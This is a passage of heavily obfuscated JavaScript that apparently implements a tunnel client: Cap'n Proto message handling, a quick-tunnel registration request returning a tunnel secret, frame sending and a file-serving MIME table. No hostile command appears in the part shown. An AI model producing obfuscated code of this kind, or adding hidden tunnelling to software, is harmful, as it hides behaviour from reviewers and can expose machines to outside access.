        for (let d = 0x0; a[i3(0x38b)](d, this['words']['length']); d++) {
            c[i3(0x5e7)](a[i3(0x69c)](this[i3(0x87c)][d], 0xffffffffffffffffn), d * 0x8);
        }
        return Buffer[i3(0x10da)]([
            b,
            c
        ]);
    }
}
function a0bk(a) {
    const i4 = a0dc, b = new a0bj(), c = b[i4(0xd72)](0x1), d = b['alloc'](0x1), f = b[i4(0xd72)](0x1);
    b[i4(0x95c)](c, d, 0x1, 0x1), b[i4(0xfa6)](d, 0x0, 0x8);
    const g = b[i4(0xd72)](0x1);
    return b['alloc'](0x1), b[i4(0x95c)](f, g, 0x1, 0x1), b[i4(0xf63)](g, 0x0, a), b[i4(0x5ec)]();
}
function a0bl(a, b, c, d, f, g) {
    const i5 = a0dc, h = {
            'YZLqm': function (H, I) {
                return H | I;
            },
            'LkPSV': function (H, I) {
                return H & I;
            },
            'VDGKu': i5(0x759),
            'vTkvd': i5(0xd71),
            'tmbed': i5(0x4be),
            'EHFSJ': i5(0x3da)
        }, i = new a0bj(), j = i[i5(0xd72)](0x1), k = i['alloc'](0x1), l = i[i5(0xd72)](0x1);
    i[i5(0x95c)](j, k, 0x1, 0x1), i[i5(0xfa6)](k, 0x0, 0x2);
    const m = i[i5(0xd72)](0x1), n = i[i5(0xd72)](0x1);
    i[i5(0xd72)](0x1);
    const o = i[i5(0xd72)](0x1), p = i[i5(0xd72)](0x1);
    i[i5(0xd72)](0x1), i['structPtr'](l, m, 0x3, 0x3), i[i5(0xf63)](m, 0x0, a), i[i5(0x45a)](n, 0xf71695ec7fe85497n);
    const q = i[i5(0xd72)](0x1), r = i['alloc'](0x1);
    i['structPtr'](o, q, 0x1, 0x1), i['setU16'](q, 0x4, 0x1);
    const s = i['alloc'](0x1);
    i[i5(0xd72)](0x1), i['structPtr'](r, s, 0x1, 0x1), i[i5(0xf63)](s, 0x0, b);
    const t = i[i5(0xd72)](0x1);
    i[i5(0xd72)](0x1), i[i5(0x95c)](p, t, 0x0, 0x2);
    const u = i['alloc'](0x1), v = i[i5(0xd72)](0x1), w = i[i5(0xd72)](0x1), x = i[i5(0xd72)](0x1);
    i[i5(0x95c)](t, u, 0x1, 0x3), i[i5(0xfc0)](u, 0x0, g);
    const y = i[i5(0xd72)](0x1), z = i[i5(0xd72)](0x1);
    i[i5(0x95c)](v, y, 0x0, 0x2), i[i5(0xf34)](y, c, !![]), i[i5(0xf34)](z, d), i[i5(0xf34)](w, f);
    const A = i[i5(0xd72)](0x1), B = i['alloc'](0x1);
    i[i5(0xd72)](0x1), i['structPtr'](x, A, 0x1, 0x2);
    const C = i['alloc'](0x1), D = i[i5(0xd72)](0x1), E = i[i5(0xd72)](0x1), F = i[i5(0xd72)](0x1);
    i[i5(0x95c)](B, C, 0x0, 0x4);
    const G = a0k['randomBytes'](0x10);
    return G[0x6] = h[i5(0x1000)](h[i5(0xd24)](G[0x6], 0xf), 0x40), G[0x8] = h[i5(0x1000)](h[i5(0xd24)](G[0x8], 0x3f), 0x80), i[i5(0xf34)](C, G), i['writeTextList'](D, [
        h[i5(0x33b)],
        h['vTkvd']
    ]), i[i5(0xf34)](E, h[i5(0x326)], !![]), i[i5(0xf34)](F, h[i5(0xf6a)], !![]), i['finish']();
}
function a0bm(a) {
    const i6 = a0dc, b = {
            'FCgXa': function (f, g) {
                return f >= g;
            },
            'dlMnf': function (f, g) {
                return f - g;
            },
            'RhRWv': function (f, g) {
                return f + g;
            },
            'NnatV': function (f, g) {
                return f + g;
            },
            'JyFtZ': function (f, g) {
                return f * g;
            },
            'aLfFn': function (f, g) {
                return f < g;
            },
            'sVyPD': function (f, g) {
                return f * g;
            },
            'Qbsnf': function (f, g) {
                return f + g;
            },
            'mlsMT': function (f, g) {
                return f - g;
            },
            'GJYxf': function (f, g) {
                return f !== g;
            },
            'sABKC': i6(0x4cd),
            'nxnjg': function (f, g) {
                return f + g;
            }
        }, c = [];
    let d = 0x0;
    while (b['FCgXa'](b['dlMnf'](a[i6(0x77b)], d), 0x8)) {
        const f = a[i6(0xc0)](d), g = a[i6(0xc0)](b[i6(0x5f0)](d, 0x4)), h = b[i6(0x5f0)](f, 0x1);
        let j = b[i6(0xb39)](h, 0x1), k = b['JyFtZ'](j, 0x4);
        k % 0x8 && (k += 0x4);
        if (b[i6(0x52c)](a[i6(0x77b)] - d, k))
            break;
        const l = [g];
        for (let n = 0x1; b[i6(0x52c)](n, h); n++) {
            l[i6(0x685)](a[i6(0xc0)](b['RhRWv'](d, 0x4) + b[i6(0xcd)](n, 0x4)));
        }
        const m = b['Qbsnf'](k, l[i6(0x1039)]((o, p) => o + p, 0x0) * 0x8);
        if (b['aLfFn'](b['mlsMT'](a[i6(0x77b)], d), m))
            break;
        if (b['GJYxf'](h, 0x1))
            throw new Error(b[i6(0xdee)]);
        c[i6(0x685)](a[i6(0x1b8)](b[i6(0x1171)](d, k), d + m)), d += m;
    }
    return [
        c,
        a['subarray'](d)
    ];
}
function a0bn(a, b) {
    const i7 = a0dc, c = {
            'qXLqv': function (j, k) {
                return j >= k;
            },
            'HQJaG': 'Cap\x27n\x20Proto\x20pointer\x20out\x20of\x20bounds',
            'tPdmF': function (j, k) {
                return j !== k;
            },
            'ctVMc': function (j, k) {
                return j & k;
            },
            'QvlRG': 'expected\x20Cap\x27n\x20Proto\x20struct\x20pointer',
            'hNvUE': function (j, k) {
                return j & k;
            },
            'xXWFc': function (j, k) {
                return j >> k;
            },
            'zkssH': function (j, k) {
                return j + k;
            },
            'GdaRu': function (j, k) {
                return j(k);
            },
            'KdHJE': function (j, k) {
                return j >> k;
            },
            'aaLvH': function (j, k) {
                return j(k);
            },
            'gfiKc': function (j, k) {
                return j & k;
            },
            'FsBQu': function (j, k) {
                return j < k;
            },
            'SMxAc': function (j, k) {
                return j > k;
            }
        };
    if (c[i7(0x1096)](b, a[i7(0x77b)]))
        throw new Error(c[i7(0xe6e)]);
    const d = a[b];
    if (c[i7(0x1068)](c[i7(0x10f)](d, 0x3n), 0x0n))
        throw new Error(c[i7(0xc98)]);
    let f = c[i7(0xff1)](c['xXWFc'](d, 0x2n), 0x3fffffffn);
    f & 0x20000000n && (f -= 0x40000000n);
    const g = c[i7(0x6e1)](b, 0x1) + c[i7(0x1069)](Number, f), h = c[i7(0x1069)](Number, c[i7(0xb45)](d, 0x20n) & 0xffffn), i = c[i7(0x138)](Number, c[i7(0xe3)](d >> 0x30n, 0xffffn));
    if (c[i7(0xc57)](g, 0x0) || c[i7(0x47a)](c[i7(0x6e1)](g, h) + i, a['length']))
        throw new Error(i7(0x10c9));
    return [
        g,
        h,
        i
    ];
}
function a0bo(a) {
    const i8 = a0dc, b = {
            'LUjmx': function (d, f) {
                return d + f;
            }
        }, c = [];
    for (let d = 0x0; b[i8(0xb29)](d, 0x8) <= a[i8(0x77b)]; d += 0x8) {
        c[i8(0x685)](a['readBigUInt64LE'](d));
    }
    return c;
}
function a0bp(a, b) {
    const i9 = a0dc, c = {
            'RTRPI': function (p, q) {
                return p >= q;
            },
            'kbHdK': function (p, q) {
                return p !== q;
            },
            'cNwYP': function (p, q) {
                return p & q;
            },
            'hodMZ': function (p, q) {
                return p !== q;
            },
            'uSeuJ': function (p, q) {
                return p >> q;
            },
            'XfzKo': function (p, q) {
                return p + q;
            },
            'bGPQJ': function (p, q) {
                return p + q;
            },
            'vUXIj': function (p, q) {
                return p(q);
            },
            'DczpJ': function (p, q) {
                return p(q);
            },
            'iDxwC': function (p, q) {
                return p >> q;
            },
            'ilCZX': function (p, q) {
                return p < q;
            },
            'NKGvH': function (p, q) {
                return p !== q;
            },
            'uapxu': function (p, q) {
                return p(q);
            },
            'OTxTX': function (p, q) {
                return p >> q;
            },
            'lYPJy': function (p, q) {
                return p & q;
            },
            'yrIEC': function (p, q) {
                return p >> q;
            },
            'LUmjO': function (p, q) {
                return p + q;
            },
            'AlwpZ': function (p, q) {
                return p < q;
            },
            'gaXvo': function (p, q) {
                return p * q;
            },
            'bzLOp': function (p, q) {
                return p + q;
            },
            'FVZre': function (p, q) {
                return p * q;
            },
            'yjkhJ': function (p, q, r) {
                return p(q, r);
            },
            'oclMs': function (p, q) {
                return p + q;
            },
            'VgODp': function (p, q) {
                return p + q;
            }
        };
    if (c[i9(0xafc)](b, a[i9(0x77b)]))
        return null;
    const d = a[b];
    if (c[i9(0x819)](c[i9(0xf33)](d, 0x3n), 0x1n) || c[i9(0xa99)](c[i9(0xf33)](c[i9(0xfa5)](d, 0x20n), 0x7n), 0x7n))
        return null;
    let f = d >> 0x2n & 0x3fffffffn;
    c[i9(0xf33)](f, 0x20000000n) && (f -= 0x40000000n);
    const g = c[i9(0x11a9)](c[i9(0x453)](b, 0x1), c[i9(0xc11)](Number, f)), h = c[i9(0xdef)](Number, c[i9(0xb85)](d, 0x23n));
    if (c['ilCZX'](g, 0x0) || c[i9(0xafc)](g, a[i9(0x77b)]))
        return null;
    const j = a[g];
    if (c[i9(0x327)](j & 0x3n, 0x0n))
        return null;
    const k = c[i9(0x9c6)](Number, j >> 0x20n & 0xffffn), l = c['vUXIj'](Number, c[i9(0x68d)](j, 0x30n) & 0xffffn), m = c[i9(0xc11)](Number, c[i9(0xbc9)](c[i9(0x8f5)](j, 0x2n), 0x3fffffffn)), n = c['LUmjO'](k, l);
    if (c[i9(0x4a6)](l, 0x2) || n === 0x0 || c[i9(0x831)](n, m) !== h)
        return null;
    if (c[i9(0x4c1)](c['LUmjO'](g, 0x1), c[i9(0x831)](n, m)) > a[i9(0x77b)])
        return null;
    const o = [];
    for (let p = 0x0; c['AlwpZ'](p, m); p++) {
        const q = g + 0x1 + c[i9(0x113b)](p, n);
        o['push']([
            c['yjkhJ'](a0bq, a, c[i9(0x11a9)](q, k)),
            c['yjkhJ'](a0bq, a, c[i9(0x910)](c[i9(0x979)](q, k), 0x1))
        ]);
    }
    return o;
}
function a0bq(a, b) {
    const ia = a0dc, c = {
            'lRjke': function (m, n) {
                return m >= n;
            },
            'dRarJ': function (m, n) {
                return m !== n;
            },
            'yJqVx': function (m, n) {
                return m & n;
            },
            'kooDW': function (m, n) {
                return m >> n;
            },
            'ouKgH': function (m, n) {
                return m + n;
            },
            'sUqfB': function (m, n) {
                return m(n);
            },
            'pnyUN': function (m, n) {
                return m & n;
            },
            'giQUa': function (m, n) {
                return m >> n;
            },
            'uZonI': function (m, n) {
                return m < n;
            },
            'wQqBU': function (m, n) {
                return m * n;
            },
            'isJVz': function (m, n) {
                return m < n;
            },
            'PBSdL': function (m, n) {
                return m & n;
            },
            'HArkC': function (m, n) {
                return m * n;
            }
        };
    if (c[ia(0xa63)](b, a[ia(0x77b)]))
        return '';
    const d = a[b];
    if (c[ia(0xdab)](d & 0x3n, 0x1n))
        return '';
    let f = c['yJqVx'](c[ia(0x792)](d, 0x2n), 0x3fffffffn);
    c[ia(0xf15)](f, 0x20000000n) && (f -= 0x40000000n);
    const g = c[ia(0x67f)](c[ia(0x67f)](b, 0x1), c['sUqfB'](Number, f)), h = c[ia(0xa69)](Number, c[ia(0x9da)](c['kooDW'](d, 0x20n), 0x7n)), j = Number(c['giQUa'](d, 0x23n)), k = Math['ceil'](j / 0x8);
    if (h !== 0x2 || c['uZonI'](g, 0x0) || g + k > a['length'])
        return '';
    const l = Buffer['alloc'](c[ia(0x963)](k, 0x8));
    for (let m = 0x0; c['isJVz'](m, k); m++) {
        l['writeBigUInt64LE'](c[ia(0xf75)](a[g + m], 0xffffffffffffffffn), c[ia(0xded)](m, 0x8));
    }
    return l[ia(0x1b8)](0x0, j)[ia(0x1165)]('utf8')['replace'](/\0+$/, '');
}
function a0b(a, b) {
    a = a - 0x7c;
    const c = a0a();
    let d = c[a];
    if (a0b['WWOHsF'] === undefined) {
        var e = function (h) {
            const i = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/=';
            let j = '', l = '';
            for (let m = 0x0, n, o, p = 0x0; o = h['charAt'](p++); ~o && (n = m % 0x4 ? n * 0x40 + o : o, m++ % 0x4) ? j += String['fromCharCode'](0xff & n >> (-0x2 * m & 0x6)) : 0x0) {
                o = i['indexOf'](o);
            }
            for (let q = 0x0, r = j['length']; q < r; q++) {
                l += '%' + ('00' + j['charCodeAt'](q)['toString'](0x10))['slice'](-0x2);
            }
            return decodeURIComponent(l);
        };
        a0b['ZQKLXq'] = e, a0b['gfOkzw'] = {}, a0b['WWOHsF'] = !![];
    }
    const f = c[0x0];
    a0b['vNFupG'] !== f && (a0b['gfOkzw'] = {}, a0b['vNFupG'] = f);
    const g = a0b['gfOkzw'][a];
    return g === undefined ? (d = a0b['ZQKLXq'](d), a0b['gfOkzw'][a] = d) : d = g, d;
}
function a0br(a) {
    const ib = a0dc, b = {
            'QTXku': function (u, v) {
                return u % v;
            },
            'nSYYj': 'short\x20Cap\x27n\x20Proto\x20return',
            'sveqw': function (u, v, w) {
                return u(v, w);
            },
            'ZUbbr': function (u, v) {
                return u < v;
            },
            'mLHAP': function (u, v) {
                return u !== v;
            },
            'rVHeZ': function (u, v) {
                return u & v;
            },
            'HhdjQ': function (u, v, w) {
                return u(v, w);
            },
            'fljuh': function (u, v) {
                return u + v;
            },
            'CljHY': function (u, v) {
                return u(v);
            },
            'pMpEt': function (u, v) {
                return u & v;
            },
            'PxnrN': function (u, v) {
                return u >> v;
            },
            'IXRXI': function (u, v) {
                return u === v;
            },
            'QSTXE': function (u, v, w) {
                return u(v, w);
            },
            'qsjRP': function (u, v, w) {
                return u(v, w);
            },
            'aqErw': function (u, v) {
                return u + v;
            },
            'QGzai': ib(0x8c8),
            'SYveS': function (u, v, w) {
                return u(v, w);
            },
            'cEdOJ': function (u, v) {
                return u + v;
            },
            'XrRwF': function (u, v, w) {
                return u(v, w);
            },
            'Qjkts': function (u, v) {
                return u + v;
            },
            'EFklI': function (u, v) {
                return u > v;
            },
            'NsTHf': function (u, v) {
                return u === v;
            },
            'jcjET': function (u, v) {
                return u + v;
            },
            'bORNj': function (u, v) {
                return u || v;
            }
        };
    if (b[ib(0xef7)](a[ib(0x77b)], 0x8) || a[ib(0x77b)] < 0x10)
        throw new Error(b[ib(0xf08)]);
    const c = a0bo(a);
    let d, f, g;
    [d, f, g] = b[ib(0x1127)](a0bn, c, 0x0);
    if (b[ib(0xea6)](f, 0x1) || b['mLHAP'](b[ib(0xa57)](c[d], 0xffffn), 0x3n))
        throw new Error(ib(0xe47));
    const [h, i, j] = b[ib(0x887)](a0bn, c, b[ib(0x24e)](d, f)), k = b['CljHY'](Number, b[ib(0x821)](b['PxnrN'](c[h], 0x30n), 0xffffn));
    if (b[ib(0xd7f)](k, 0x4)) {
        const [u, v] = b[ib(0x626)](a0bn, c, b[ib(0x24e)](h, i));
        return {
            'ok': ![],
            'error': b['qsjRP'](a0bq, c, b[ib(0x11a4)](u, v)) || 'unknown\x20error'
        };
    }
    if (b['mLHAP'](k, 0x0))
        return {
            'ok': ![],
            'error': b[ib(0x24e)](b[ib(0xfc1)], k)
        };
    const [l, m, n] = b[ib(0xeb0)](a0bn, c, b[ib(0x24e)](h, i));
    if (!n)
        return {
            'ok': ![],
            'error': ib(0x1d9)
        };
    const o = c[l + m];
    if (b[ib(0xd7f)](b[ib(0x821)](o, 0x3n), 0x3n))
        return {
            'ok': ![],
            'bootstrap': !![]
        };
    let p, q, r;
    [p, q, r] = b['HhdjQ'](a0bn, c, b[ib(0x3ab)](l, m));
    q === 0x0 && b[ib(0xd7f)](r, 0x1) && ([p, q, r] = b[ib(0x9a5)](a0bn, c, b[ib(0xa5b)](p, q)));
    const s = b[ib(0x6e2)](q, 0x0) ? b[ib(0x62d)](Number, c[p] & 0xffffn) : 0x0;
    if (b[ib(0x8ed)](s, 0x1)) {
        const [w, x] = a0bn(c, b['jcjET'](p, q)), y = a0bq(c, b[ib(0xa5b)](b['aqErw'](w, x), 0x1));
        return {
            'ok': !![],
            'location': y
        };
    }
    const t = a0bq(c, p + q);
    return {
        'ok': ![],
        'error': b[ib(0x1007)](t, ib(0x169))
    };
}
function a0bs(a) {
    const ic = a0dc, b = {
            'hdEPg': function (h, i) {
                return h(i);
            },
            'ojeRp': 'empty\x20Cap\x27n\x20Proto\x20ConnectRequest',
            'yfDoI': function (h, i, j) {
                return h(i, j);
            },
            'UyvOn': function (h, i) {
                return h < i;
            },
            'JQJww': ic(0xe70),
            'kfArt': function (h, i) {
                return h & i;
            },
            'prTtf': function (h, i, j) {
                return h(i, j);
            },
            'VqIoY': function (h, i) {
                return h + i;
            }
        }, c = b[ic(0x613)](a0bo, a);
    if (!c['length'])
        throw new Error(b[ic(0xb3d)]);
    let d, f, g;
    [d, f, g] = b[ic(0xf7e)](a0bn, c, 0x0);
    if (b[ic(0x5a2)](f, 0x1) || b[ic(0x5a2)](g, 0x2))
        throw new Error(b[ic(0xb44)]);
    return {
        'dest': b['yfDoI'](a0bq, c, d + f),
        'type': b[ic(0x613)](Number, b[ic(0x10cb)](c[d], 0xffffn)),
        'metadata': b['prTtf'](a0bp, c, b[ic(0xd0f)](d + f, 0x1)) || []
    };
}
function a0bt(a, b) {
    const id = a0dc, c = {
            'GbbZa': function (h, i) {
                return h + i;
            },
            'HydDA': function (h, i) {
                return h || i;
            }
        }, d = new a0bj(), f = d[id(0xd72)](0x1), g = d[id(0xd72)](0x2);
    return d[id(0x95c)](f, g, 0x0, 0x2), d[id(0xf34)](g, c['HydDA'](a, ''), !![]), d['writeStructList'](c['GbbZa'](g, 0x1), b[id(0x77b)], 0x0, 0x2, (h, i) => {
        const ie = id;
        d[ie(0xf34)](i, b[h][0x0], !![]), d[ie(0xf34)](c['GbbZa'](i, 0x1), b[h][0x1], !![]);
    }), d[id(0x5ec)]();
}
const a0bu = {
    '.js': a0dc(0x6bb),
    '.mjs': a0dc(0x6bb),
    '.css': a0dc(0x2b2),
    '.json': a0dc(0x18e),
    '.map': 'application/json;\x20charset=utf-8',
    '.wasm': a0dc(0xdd1),
    '.html': a0dc(0xeaa),
    '.htm': 'text/html;\x20charset=utf-8',
    '.svg': 'image/svg+xml',
    '.xml': a0dc(0x91b),
    '.woff': a0dc(0x7ff),
    '.woff2': a0dc(0x7ff),
    '.png': a0dc(0x8b8),
    '.jpg': a0dc(0xb74),
    '.jpeg': 'image/jpeg',
    '.gif': a0dc(0x7ee),
    '.ico': 'image/x-icon'
};
function a0bv(a) {
    const ig = a0dc, b = {
            'loiQC': function (f, g) {
                return f < g;
            }
        }, c = a['endsWith']('/') ? a[ig(0xb3a)](0x0, -0x1) : a, d = c[ig(0x1a6)]('.');
    if (b[ig(0x628)](d, 0x0))
        return '';
    return a0bu[c['slice'](d)['toLowerCase']()] || '';
}
function a0bw(a) {
    const ih = a0dc, b = {
            'lSgLB': function (c, d) {
                return c !== d;
            },
            'hQesK': ih(0x810),
            'poVCs': ih(0x1fe),
            'hjVWZ': function (c, d) {
                return c + d;
            },
            'PuEHf': function (c, d) {
                return c % d;
            },
            'xSugV': ih(0xc23)
        };
    if (Array[ih(0xb1a)](a))
        return Buffer[ih(0x877)](a);
    if (b[ih(0x234)](typeof a, b[ih(0xe10)]))
        throw new Error(b['poVCs']);
    return Buffer[ih(0x877)](b[ih(0x854)](a, '='[ih(0x406)](b[ih(0x811)](-a['length'], 0x4))), b[ih(0xf0b)]);
}
const a0bx = /^[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}$/;
function a0by(a) {
    const ii = a0dc, b = {
            'KFzWt': ii(0xe27),
            'pwLKf': function (c, d) {
                return c(d);
            },
            'MRLKw': function (c, d) {
                return c + d;
            },
            'FMHlP': '):\x20',
            'rkQDe': ii(0x6d3),
            'ihmoj': function (c, d) {
                return c(d);
            },
            'alwsa': function (c, d) {
                return c !== d;
            },
            'vPwQF': ii(0xc41),
            'Xrhjz': ii(0xb72),
            'MfAYM': ii(0x384),
            'fZmWr': ii(0x199),
            'ybYwu': ii(0x8fa),
            'dwTQf': ii(0x3bd),
            'uygWo': function (c, d) {
                return c === d;
            },
            'TkmJP': ii(0xdbc),
            'WrocH': ii(0x1f9),
            'KhKae': ii(0x1014)
        };
    return new Promise((c, d) => {
        const ij = ii, f = {
                'nAgvw': b[ij(0xff9)],
                'bhRGD': function (j, k) {
                    const ik = ij;
                    return b[ik(0xdde)](j, k);
                },
                'JLQwT': function (j, k) {
                    return b['MRLKw'](j, k);
                },
                'ZKgbj': function (j, k) {
                    const il = ij;
                    return b[il(0xf22)](j, k);
                },
                'HSvZn': b[ij(0x8bc)],
                'ofLub': b['rkQDe'],
                'biIOT': function (j, k) {
                    const im = ij;
                    return b[im(0x48f)](j, k);
                },
                'iLJIX': function (j, k) {
                    const io = ij;
                    return b[io(0x97e)](j, k);
                },
                'hSPwE': ij(0x810),
                'LvMtZ': ij(0x646),
                'WOnJS': b[ij(0x383)],
                'Aafny': function (j, k) {
                    return j(k);
                },
                'LMfhk': function (j, k) {
                    return j + k;
                },
                'ygwqa': 'invalid\x20quick\x20tunnel\x20response:\x20',
                'ecbxU': b[ij(0xb2e)],
                'EGABW': b['MfAYM'],
                'NmSWD': b[ij(0x370)]
            };
        let g;
        try {
            g = new URL(a[ij(0xe3b)](/\/+$/, '') + b['ybYwu']);
        } catch (j) {
            b[ij(0x48f)](d, new Error(b['dwTQf'] + j[ij(0x163)]));
            return;
        }
        const h = b[ij(0x732)](g[ij(0x7e4)], b[ij(0x479)]) ? a0h : a0g, i = h['request'](g, {
                'method': b[ij(0x34c)],
                'headers': {
                    'Content-Type': ij(0xdda),
                    'User-Agent': b[ij(0xb58)]
                },
                'timeout': 0x3a98
            }, k => {
                const ip = ij, l = {
                        'KxeXc': f[ip(0x1172)],
                        'mCfXs': function (n, o) {
                            const iq = ip;
                            return f[iq(0x1fb)](n, o);
                        },
                        'BrvSj': function (n, o) {
                            const ir = ip;
                            return f[ir(0x407)](n, o);
                        },
                        'NYqbC': function (n, o) {
                            return f['ZKgbj'](n, o);
                        },
                        'AbPPK': f['HSvZn'],
                        'DiXeh': f[ip(0x76b)],
                        'SQNuH': function (n, o) {
                            const is = ip;
                            return f[is(0xbcd)](n, o);
                        },
                        'YryKl': ip(0x1cb),
                        'vwOlr': function (n, o) {
                            const it = ip;
                            return f[it(0x9ef)](n, o);
                        },
                        'BpngM': f['hSPwE'],
                        'xmPxV': f['LvMtZ'],
                        'yMzYD': f[ip(0xc22)],
                        'Kjtre': function (n, o) {
                            const iu = ip;
                            return f[iu(0x1fb)](n, o);
                        },
                        'HGGlf': function (n, o) {
                            const iv = ip;
                            return f[iv(0x67e)](n, o);
                        },
                        'QbLdw': function (n, o) {
                            return f['LMfhk'](n, o);
                        },
                        'fYbYg': f[ip(0x1c9)]
                    }, m = [];
                k['on'](f[ip(0x55e)], n => m[ip(0x685)](n)), k['on'](f[ip(0xbfd)], d), k['on'](f[ip(0xe2c)], () => {
                    const iw = ip, n = Buffer[iw(0x10da)](m), o = k['statusCode'];
                    let p;
                    try {
                        p = JSON[iw(0x29e)](n['toString'](l['KxeXc']));
                    } catch (r) {
                        l['mCfXs'](d, new Error(l[iw(0x1b6)](l[iw(0xecc)](iw(0xe2f) + o, l[iw(0xc04)]), n['subarray'](0x0, 0x12c)[iw(0x1165)](l[iw(0x236)]))));
                        return;
                    }
                    const q = p[iw(0x43d)] || {};
                    if (!(p['success'] ?? !![]) || !q) {
                        l[iw(0xa6c)](d, new Error(l[iw(0x48a)] + JSON[iw(0xe5f)](p[iw(0xf0)])));
                        return;
                    }
                    try {
                        const s = l[iw(0x598)](String, q['id']);
                        if (!a0bx['test'](s))
                            throw new Error(l['YryKl']);
                        if (l[iw(0x7d1)](typeof q[iw(0x1099)], 'string') || typeof q[iw(0xe37)] !== l[iw(0x101f)])
                            throw new Error(l[iw(0xa0e)]);
                        const t = l[iw(0x598)](a0bw, q[iw(0x39c)]), u = Buffer[iw(0x877)](s[iw(0xe3b)](/-/g, ''), l[iw(0x43e)]);
                        l['Kjtre'](c, [
                            q[iw(0xe37)],
                            q[iw(0x1099)],
                            t,
                            u
                        ]);
                    } catch (v) {
                        l[iw(0xd26)](d, new Error(l[iw(0xe01)](l[iw(0x2a0)], v[iw(0x163)])));
                    }
                });
            });
        i['on'](b['MfAYM'], k => d(new Error('requesting\x20quick\x20tunnel\x20failed:\x20' + k[ij(0x163)]))), i['end']();
    });
}
function a0bz(a) {
    const ix = a0dc;
    return a[ix(0xd29)](([b, c]) => Buffer[ix(0x877)](b, ix(0xe27))['toString'](ix(0xc23))[ix(0xe3b)](/=+$/, '') + ':' + Buffer['from'](c, ix(0xe27))[ix(0x1165)](ix(0xc23))[ix(0xe3b)](/=+$/, ''))[ix(0x801)](';');
}
class a0bA {
    constructor(a) {
        const iy = a0dc, b = {
                'Sejwd': iy(0x184),
                'Bhltu': 'data',
                'qQwyu': iy(0x23b)
            }, c = b[iy(0xc5c)]['split']('|');
        let d = 0x0;
        while (!![]) {
            switch (c[d++]) {
            case '0':
                this['errored'] = null;
                continue;
            case '1':
                this[iy(0xa93)] = [];
                continue;
            case '2':
                this[iy(0xce1)] = Buffer[iy(0xd72)](0x0);
                continue;
            case '3':
                a['on']('error', f => {
                    const iz = iy;
                    this[iz(0x10f0)] = f, this['_drain']();
                });
                continue;
            case '4':
                this['socket'] = a;
                continue;
            case '5':
                this[iy(0xba1)] = ![];
                continue;
            case '6':
                a['on']('end', () => {
                    const iA = iy;
                    this[iA(0xba1)] = !![], this['_drain']();
                });
                continue;
            case '7':
                a['on'](b[iy(0xa3b)], f => {
                    const iB = iy;
                    this[iB(0xce1)] = this[iB(0xce1)][iB(0x77b)] ? Buffer['concat']([
                        this[iB(0xce1)],
                        f
                    ]) : f, this[iB(0x1197)]();
                });
                continue;
            case '8':
                a['on'](b['qQwyu'], () => {
                    const iC = iy;
                    this[iC(0xba1)] = !![], this[iC(0x1197)]();
                });
                continue;
            }
            break;
        }
    }
    ['_drain']() {
        const iD = a0dc, a = {
                'BCjLm': function (b, c) {
                    return b > c;
                },
                'WYcqW': function (b, c) {
                    return b >= c;
                },
                'ZBKDe': function (b, c) {
                    return b !== c;
                },
                'pDukH': iD(0xb50)
            };
        while (a[iD(0xd3)](this[iD(0xa93)][iD(0x77b)], 0x0)) {
            const b = this[iD(0xa93)][0x0];
            if (a[iD(0x22c)](this[iD(0xce1)][iD(0x77b)], b[iD(0xfa7)])) {
                this['waiters'][iD(0x78d)]();
                const c = this['buffer'][iD(0x1b8)](0x0, b[iD(0xfa7)]);
                this[iD(0xce1)] = this[iD(0xce1)][iD(0x1b8)](b['need']), b[iD(0x7b6)](c);
            } else {
                if (a['ZBKDe'](this[iD(0x10f0)], null))
                    this[iD(0xa93)][iD(0x78d)](), b[iD(0x8a3)](this['errored']);
                else {
                    if (this['closed'])
                        this['waiters'][iD(0x78d)](), b[iD(0x8a3)](new Error(a[iD(0x1189)]));
                    else
                        break;
                }
            }
        }
    }
    ['readExact'](a) {
        const iE = a0dc, b = {
                'DgPle': function (c, d) {
                    return c !== d;
                },
                'LpaAZ': function (c, d) {
                    return c >= d;
                },
                'ZCLBa': 'connection\x20closed'
            };
        if (b['DgPle'](this[iE(0x10f0)], null))
            return Promise['reject'](this[iE(0x10f0)]);
        if (b[iE(0x7fa)](this[iE(0xce1)][iE(0x77b)], a)) {
            const c = this[iE(0xce1)][iE(0x1b8)](0x0, a);
            return this[iE(0xce1)] = this[iE(0xce1)][iE(0x1b8)](a), Promise[iE(0x7b6)](c);
        }
        if (this[iE(0xba1)])
            return Promise[iE(0x8a3)](new Error(b[iE(0x1c6)]));
        return new Promise((d, f) => {
            const iF = iE;
            this[iF(0xa93)][iF(0x685)]({
                'need': a,
                'resolve': d,
                'reject': f
            }), this[iF(0x1197)]();
        });
    }
}
class a0bB {
    constructor(a, b, c, d, f, g, h, i = null, j = ![], k = null) {
        const iG = a0dc;
        this['sock'] = a, this[iG(0x96e)] = new a0bA(a), this[iG(0xaed)] = b, this['accountTag'] = c, this['tunnelSecret'] = d, this[iG(0xc85)] = f, this[iG(0x117d)] = g, this[iG(0x340)] = h, this['tunnelUrl'] = i, this[iG(0xf9f)] = j, this[iG(0xbe)] = k || { 'printed': ![] }, this[iG(0xabb)] = new a0bf(), this[iG(0x9ba)] = 0xffff, this['streamWindows'] = new Map(), this[iG(0x3ec)] = a0b6, this[iG(0x6f2)] = new Map(), this['control'] = null, this[iG(0x68a)] = ![], this[iG(0xf19)] = ![], this[iG(0x105f)] = ![], this[iG(0xdb2)] = [];
    }
    [a0dc(0x3d1)](a, b, c, d = Buffer[a0dc(0xd72)](0x0)) {
        const iH = a0dc, f = {
                'QKTjP': function (h, i) {
                    return h > i;
                },
                'iapxN': function (h, i) {
                    return h & i;
                }
            };
        if (f[iH(0x29a)](d[iH(0x77b)], 0xffffff))
            throw new Error(iH(0xf02));
        const g = Buffer[iH(0xd72)](0x9);
        g['writeUIntBE'](d[iH(0x77b)], 0x0, 0x3), g[0x3] = a, g[0x4] = b, g[iH(0x62e)](f[iH(0xf6f)](c, 0x7fffffff), 0x5), this[iH(0x612)][iH(0x438)](Buffer['concat']([
            g,
            d
        ]));
    }
    ['sendHeaders'](a, b, c = ![]) {
        const iI = a0dc, d = {
                'jFzdo': function (h, i) {
                    return h(i);
                },
                'wOFDf': function (h, i) {
                    return h | i;
                }
            }, f = d[iI(0x325)](a0bi, b), g = d['wOFDf'](0x4, c ? 0x1 : 0x0);
        this['sendFrame'](0x1, g, a, f);
    }
    [a0dc(0xb25)](a) {
        const iJ = a0dc, b = {
                'NQeKR': function (c, d) {
                    return c > d;
                },
                'zBsiO': function (c, d) {
                    return c > d;
                }
            };
